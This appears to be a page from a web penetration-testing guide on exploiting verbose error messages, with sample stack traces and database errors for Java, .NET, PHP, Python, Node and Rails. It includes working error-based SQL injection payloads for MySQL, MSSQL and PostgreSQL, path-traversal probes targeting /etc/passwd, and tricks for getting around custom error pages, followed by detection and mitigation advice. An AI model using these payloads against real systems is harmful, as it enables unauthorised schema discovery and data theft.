# Verbose Error Message Exploitation

> **OWASP Mapping:** WSTG-ERRH-01 — Testing for Improper Error Handling
> **OWASP Top 10:** A05:2021 — Security Misconfiguration
> **CWE:** CWE-209 — Generation of Error Message Containing Sensitive Information
> **Detection Risk:** Low
> **Impact Risk:** Medium

---

## Strategic Overview

Verbose error messages are among the most underestimated reconnaissance sources in web application testing. When applications expose unfiltered exception details, stack traces, or database errors to end users, they reveal internal architecture, technology versions, file paths, database schemas, and sometimes credentials. This information transforms blind testing into informed, targeted attacks.

The core issue is a failure to differentiate error handling between development and production environments. Frameworks default to verbose output for developer convenience, and these defaults frequently survive into production deployments. Even when custom error pages are configured, edge cases, unusual content types, or direct requests to backend services can bypass them.

Error-based information disclosure is often the first step in attack chains. A database error that reveals table names feeds SQL injection. A stack trace that shows file paths enables local file inclusion. A framework version number narrows the CVE search space.

## Technical Deep-Dive

### Stack Trace Exposure by Framework

#### Java (Spring/Tomcat/JBoss)

Default Tomcat error pages expose full Java stack traces:

```
HTTP/1.1 500 Internal Server Error

java.lang.NullPointerException
    at com.example.service.UserService.getUser(UserService.java:45)
    at com.example.controller.UserController.handleRequest(UserController.java:112)
    at org.springframework.web.servlet.FrameworkServlet.service(FrameworkServlet.java:897)
    at org.apache.catalina.core.ApplicationFilterChain.doFilter(ApplicationFilterChain.java:166)
```

Key information revealed: package structure (`com.example.service`), class names, line numbers, framework versions, and application server identity.

Spring Boot default error response:

```json
{
  "timestamp": "2026-03-08T10:15:30.123+00:00",
  "status": 500,
  "error": "Internal Server Error",
  "trace": "org.springframework.dao.DataIntegrityViolationException...",
  "message": "could not execute statement",
  "path": "/api/users"
}
```

#### .NET (ASP.NET/ASP.NET Core)

ASP.NET Yellow Screen of Death (YSOD) exposes source code snippets:

```
Server Error in '/Application' Application.
System.Data.SqlClient.SqlException: Invalid column name 'passwd'.
   at System.Data.SqlClient.SqlConnection.OnError(SqlException exception...)
   at System.Data.SqlClient.SqlInternalConnection.OnError(SqlException exception...)

Source File: C:\inetpub\wwwroot\App\Controllers\AuthController.cs
Line: 87
```

ASP.NET Core Developer Exception Page includes full stack trace, query strings, cookies, and HTTP headers when `app.UseDeveloperExceptionPage()` is enabled.

#### PHP

Default PHP errors expose file paths and function calls:

```
Fatal error: Uncaught TypeError: count(): Argument #1 ($value) must be of type
Countable|array, null given in /var/www/html/includes/database.php:234
Stack trace:
#0 /var/www/html/includes/database.php(234): count(NULL)
#1 /var/www/html/controllers/user.php(56): Database->query('SELECT * FROM...')
#2 /var/www/html/index.php(12): UserController->getProfile(1)
```

PHP version disclosure via error format differences (PHP 7.x vs 8.x error message syntax changes).

#### Python (Django/Flask)

Django debug mode provides the most verbose errors of any framework:

```
OperationalError at /users/profile/
no such column: users_profile.api_key

Request Method: GET
Django Version: 4.2.7
Exception Location: /app/venv/lib/python3.11/site-packages/django/db/backends/sqlite3/base.py, line 328
Python Path: ['/app', '/app/venv/lib/python3.11/site-packages']
```

Django debug pages include: full settings (with `SECRET_KEY` masked but other values visible), request/response details, SQL queries executed, template context variables, and installed middleware.

Flask in debug mode with Werkzeug debugger provides an interactive Python console:

```
Traceback (most recent call last):
  File "/app/views.py", line 23, in get_user
    user = db.session.query(User).filter_by(id=user_id).one()
```

#### Node.js (Express)

Express default error handler:

```json
{
  "error": {
    "message": "Cannot read properties of undefined (reading 'id')",
    "stack": "TypeError: Cannot read properties of undefined (reading 'id')\n    at /app/routes/users.js:45:23\n    at Layer.handle [as handle_request] (/app/node_modules/express/lib/router/layer.js:95:5)"
  }
}
```

#### Ruby on Rails

Rails development mode shows the "Better Errors" page or default Rails error page with full stack trace, source code preview, request parameters, session data, and environment variables.

```
ActiveRecord::StatementInvalid in UsersController#show
PG::UndefinedColumn: ERROR:  column users.secret_token does not exist
LINE 1: SELECT "users"."secret_token" FROM "users" WHERE "users"."id...
```

### Database Error Messages Revealing Schema

SQL error messages are particularly valuable because they expose database structure:

```sql
-- MySQL
ERROR 1054 (42S22): Unknown column 'password_hash' in 'field list'
ERROR 1146 (42S02): Table 'appdb.user_credentials' doesn't exist

-- PostgreSQL
ERROR: column "api_secret" of relation "api_keys" does not exist
ERROR: relation "admin_users" does not exist

-- Microsoft SQL Server
Msg 207, Level 16, State 1
Invalid column name 'ssn'.
Msg 208, Level 16, State 1
Invalid object name 'dbo.CreditCards'.

-- Oracle
ORA-00904: "ENCRYPTION_KEY": invalid identifier
ORA-00942: table or view "PAYMENT_TOKENS" does not exist
```

### Triggering Error Conditions

Systematic error triggering for reconnaissance:

**Invalid Input Types:**
```
GET /api/users/abc          (string where integer expected)
GET /api/users/-1           (negative values)
GET /api/users/999999999    (out-of-range values)
GET /api/users/null         (literal null)
GET /api/users/undefined    (literal undefined)
```

**SQL Injection Probes (Error-Based):**
```
GET /api/users?id=1'        (single quote)
GET /api/users?id=1"        (double quote)
GET /api/users?id=1;        (semicolon)
GET /api/users?sort=1,extractvalue(1,concat(0x7e,version()))
```

**Missing or Malformed Parameters:**
```
POST /api/users             (empty body)
POST /api/users             (missing required fields)
POST /api/users             Content-Type: application/xml (wrong content type)
```

**Oversized Input:**
```
GET /api/users?search=AAAA[10000 chars]   (buffer-length strings)
POST /upload                (oversized file upload)
```

**Path Manipulation:**
```
GET /api/users/../../../etc/passwd
GET /api/users/%00
GET /api/users/..%252f..%252f
```

### Error-Based Data Extraction

Using verbose errors as a data exfiltration channel for SQL injection:

**MySQL extractvalue/updatexml:**
```sql
' AND extractvalue(1, concat(0x7e, (SELECT table_name FROM information_schema.tables LIMIT 1))) -- -
-- Error: XPATH syntax error: '~users'
```

**MSSQL convert errors:**
```sql
' AND 1=CONVERT(int, (SELECT TOP 1 column_name FROM information_schema.columns)) -- -
-- Error: Conversion failed when converting the nvarchar value 'password_hash' to data type int.
```

**PostgreSQL cast errors:**
```sql
' AND 1=CAST((SELECT version()) AS int) -- -
-- Error: invalid input syntax for integer: "PostgreSQL 15.2"
```

### Custom Error Page Bypass

Even with custom error pages, raw errors may be accessible:

**Accept Header Manipulation:**
```
GET /api/users/invalid HTTP/1.1
Accept: application/json
-- Custom HTML error page bypassed; raw JSON error returned

GET /api/users/invalid HTTP/1.1
Accept: text/plain
-- May return unformatted error text

GET /api/users/invalid HTTP/1.1
Accept: application/xml
-- XML parsing errors may reveal different details
```

**Direct Backend Access:**
```
-- If the application server is accessible directly (bypassing reverse proxy):
GET http://internal-ip:8080/api/users/invalid
-- Raw framework error page without custom error handling
```

**Forcing Specific Error Types:**
```
-- 400 errors may have custom pages, but 500/502/503 may not
-- Try triggering different HTTP status codes
GET /api/users HTTP/1.1
Content-Length: 99999999
-- 413 Request Entity Too Large (often not customized)
```

### Environment-Based Verbosity Differences

Common environment variables controlling error verbosity:

| Framework | Production Setting | Development Default |
|-----------|-------------------|-------------------|
| Django | `DEBUG = False` | `DEBUG = True` |
| Rails | `RAILS_ENV=production` | `RAILS_ENV=development` |
| Laravel | `APP_DEBUG=false` | `APP_DEBUG=true` |
| Express | `NODE_ENV=production` | `NODE_ENV=development` |
| Spring | `server.error.include-stacktrace=never` | `always` |
| ASP.NET | `<customErrors mode="On">` | `mode="Off"` |
| Flask | `FLASK_DEBUG=0` | `FLASK_DEBUG=1` |

### Error Message Harvesting Methodology

1. **Crawl and probe** - Spider the application, noting all error responses
2. **Parameter fuzzing** - Test each parameter with type mismatches, special characters, boundary values
3. **HTTP method fuzzing** - Send unexpected methods (PUT, DELETE, PATCH) to every endpoint
4. **Content-type fuzzing** - Send mismatched content types
5. **Authentication boundary testing** - Access authenticated endpoints without tokens
6. **Catalog findings** - Map disclosed paths, versions, table names, column names

## Detection & Mitigation Awareness

**Burp Suite Techniques:**
- Passive Scanner automatically flags verbose error messages including stack traces, SQL errors, and path disclosure
- Scanner > Issues > "Detailed error messages" findings
- Response grep: configure match rules for patterns like `Exception`, `Traceback`, `at com.`, `at System.`, `line \d+`
- Intruder: fuzz parameters with error-triggering payloads, grep responses for disclosure patterns
- Use "Response extraction" to systematically collect all disclosed information

**Detection Indicators:**
- Monitoring for error rate spikes from single IP addresses
- WAF rules matching SQL error patterns in outbound responses
- Content-Security-Policy violation reports from error pages loading unexpected resources

**Common Mitigations to Verify:**
- Custom error pages for all HTTP status codes (400, 401, 403, 404, 500, 502, 503)
- Generic error messages: "An error occurred. Reference ID: ABC123"
- Centralized error logging (errors logged server-side, not displayed client-side)
- Framework-specific production mode configuration
- Reverse proxy error interception (nginx `proxy_intercept_errors on`)

## Cross-References

- [SQL Injection](../06-injection-attacks/sql-injection.md) - Error-based SQL injection leverages verbose database errors
- [Content Discovery](../02-reconnaissance/content-discovery.md) - Finding error-generating endpoints
- [Technology Fingerprinting](../02-reconnaissance/technology-fingerprinting.md) - Version disclosure through errors
- [API Error Information](api-error-information.md) - API-specific error handling issues

## References

- OWASP Testing Guide: Testing for Improper Error Handling (WSTG-ERRH-01)
- OWASP Top 10 2021: A05 Security Misconfiguration
- CWE-209: Generation of Error Message Containing Sensitive Information
- CWE-211: Externally-Generated Error Message Containing Sensitive Information
- PortSwigger Web Security Academy: Information Disclosure
- Django Documentation: Deployment Checklist (DEBUG setting)
- Spring Boot Reference: Error Handling Configuration
